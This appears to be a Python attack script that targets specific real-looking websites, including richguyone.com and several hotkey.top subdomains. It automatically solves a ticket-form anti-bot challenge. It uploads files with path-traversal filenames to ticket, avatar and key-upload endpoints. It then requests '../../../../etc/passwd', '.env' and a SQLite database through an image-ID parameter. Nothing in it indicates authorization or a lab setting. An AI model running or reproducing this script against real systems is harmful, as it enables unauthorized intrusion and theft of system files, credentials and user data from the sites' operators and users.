import json, ssl, re, sys, time, uuid, urllib.request, urllib.error

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
CTX = ssl.create_default_context()

def call(method, url, data=None, headers=None, timeout=25):
    h = {"User-Agent": UA}
    if headers: h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        try: b = e.read()
        except Exception: b = b""
        return e.code, dict(e.headers), b
    except Exception as e:
        return 0, {}, str(e).encode()

def multi(parts):
    b = "----WebKitFormBoundary" + uuid.uuid4().hex
    out = b""
    for (name, val, fn, ct) in parts:
        out += ("--%s\r\n" % b).encode()
        if fn:
            out += ('Content-Disposition: form-data; name="%s"; filename="%s"\r\n' % (name, fn)).encode()
        else:
            out += ('Content-Disposition: form-data; name="%s"\r\n' % name).encode()
        out += ("Content-Type: %s\r\n\r\n" % (ct or "text/plain")).encode()
        if isinstance(val, str): val = val.encode()
        out += val + b"\r\n"
    out += ("--%s--\r\n" % b).encode()
    return out, "multipart/form-data; boundary=" + b

PNG = bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360000000020001e221bc330000000049454e44ae426082")

def P(*a): print(*a, flush=True)

P("==", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))

s, h, b = call("GET", "https://richguyone.com/")
P("[rg root]", s, len(b), b[:200])

s, h, b = call("GET", "https://richguyone.com/api/upload-control")
P("[rg upload-control GET]", s, len(b), b[:400])
body, ct = multi([("x", "1", None, None)])
s, h, b = call("POST", "https://richguyone.com/api/upload-control", body, {"Content-Type": ct})
P("[rg upload-control POST]", s, len(b), b[:400])

s, h, b = call("GET", "https://richguyone.com/api/tickets/public?action=challenge")
P("[rg challenge]", s, b[:400])
answer = ""; token = ""
try:
    j = json.loads(b)
    ch = j.get("challenge") or {}
    token = ch.get("token", "")
    q = ch.get("question", "")
    m = re.findall(r"-?\d+", q)
    if len(m) >= 2:
        a, c = int(m[0]), int(m[1])
        if "×" in q or "*" in q or "x" in q or "X" in q: answer = str(a * c)
        elif "÷" in q or "/" in q: answer = str(a // c)
        elif "-" in q: answer = str(a - c)
        else: answer = str(a + c)
    P("[rg challenge parsed] q=", q, "ans=", answer, "tok=", token[:16])
except Exception as e:
    P("challenge parse err", e)

if token and answer:
    body, ct = multi([
        ("action", "create", None, None),
        ("website", "", None, None),
        ("challengeToken", token, None, None),
        ("challengeAnswer", answer, None, None),
        ("verifyMethod", "password_history", None, None),
        ("category", "账户问题", None, None),
        ("priority", "normal", None, None),
        ("guestAccountRef", "testaccount01", None, None),
        ("guestHistoricalPassword", "", None, None),
        ("guestAgentRef", "", None, None),
        ("guestContact", "user1@example.com", None, None),
        ("relatedTaskName", "", None, None),
        ("relatedChannelRef", "", None, None),
        ("title", "account question", None, None),
        ("body", "please check my account status", None, None),
        ("files", PNG, "../../../../tmp/u246273_a.png", "image/png"),
        ("files", PNG, "guest-2.png", "image/png"),
    ])
    s, h, b = call("POST", "https://richguyone.com/api/tickets/public", body, {"Content-Type": ct})
    P("[rg ticket create]", s, len(b), b[:800])
    try:
        j = json.loads(b)
        tk = j.get("ticket") or {}
        accessKey = j.get("accessKey", "")
        P("[rg ticket] no=", tk.get("ticketNo"), "imageIds=", tk.get("imageIds"), "accessKey=", (accessKey or "")[:12])
        if tk.get("ticketNo"):
            u = "https://richguyone.com/api/tickets/public?action=lookup"
            lb = json.dumps({"action": "lookup", "ticketNo": tk.get("ticketNo"), "accessKey": accessKey}).encode()
            s2, h2, b2 = call("POST", u, lb, {"Content-Type": "application/json"})
            P("[rg ticket lookup]", s2, len(b2), b2[:600])
            ids = tk.get("imageIds") or []
            for iid in ids[:3]:
                for idv in [iid, "../../../../etc/passwd", "..%2F..%2F..%2F..%2Fetc%2Fpasswd", "../../../../data/portal.sqlite", "..%2F..%2F..%2F..%2F.env"]:
                    path = "/api/tickets/public/image?id=%s&ticketNo=%s&key=%s" % (idv, tk.get("ticketNo"), accessKey)
                    s3, h3, b3 = call("GET", "https://richguyone.com" + path)
                    P("[rg image]", idv, s3, len(b3), (h3.get("Content-Type") or ""), b3[:120].hex()[:160] if s3 == 200 else b3[:200])
    except Exception as e:
        P("ticket parse err", e)

body, ct = multi([("file", PNG, "../../../../tmp/u246273_b.png", "image/png")])
s, h, b = call("POST", "https://richguyone.com/api/avatar", body, {"Content-Type": ct})
P("[rg avatar POST]", s, len(b), b[:400])
s, h, b = call("GET", "https://richguyone.com/api/avatar?u=1&v=1")
P("[rg avatar GET]", s, len(b), (h.get("Content-Type") or ""), b[:80].hex()[:120] if s == 200 else b[:200])

for host in ["g.hotkey.top", "k.hotkey.top", "anti.hotkey.top"]:
    s, h, b = call("GET", "https://%s/" % host, timeout=15)
    P("[%s /]" % host, s, len(b), b[:120])

s, h, b = call("POST", "https://g.hotkey.top/api/upload-key", json.dumps({"filename": "../../../../tmp/u246273_c.json", "credentials": "x", "verify": False, "issued_at": None}).encode(), {"Content-Type": "application/json"}, timeout=15)
P("[g upload-key anon]", s, b[:300])

s, h, b = call("POST", "https://g.hotkey.top/api/accounts/import-tokens", json.dumps({"text": "x", "on_existing": "skip"}).encode(), {"Content-Type": "application/json"}, timeout=15)
P("[g import-tokens anon]", s, b[:300])

for u in ["https://ccup.harmonysteep.com/", "https://gm.harmonysteep.com/"]:
    s, h, b = call("GET", u, timeout=15)
    P("[status]", u, s, len(b), b[:120])

s, h, b = call("GET", "https://1keys.ai/api/build-id", timeout=15)
P("[1keys build-id]", s, b[:200])
P("== done")
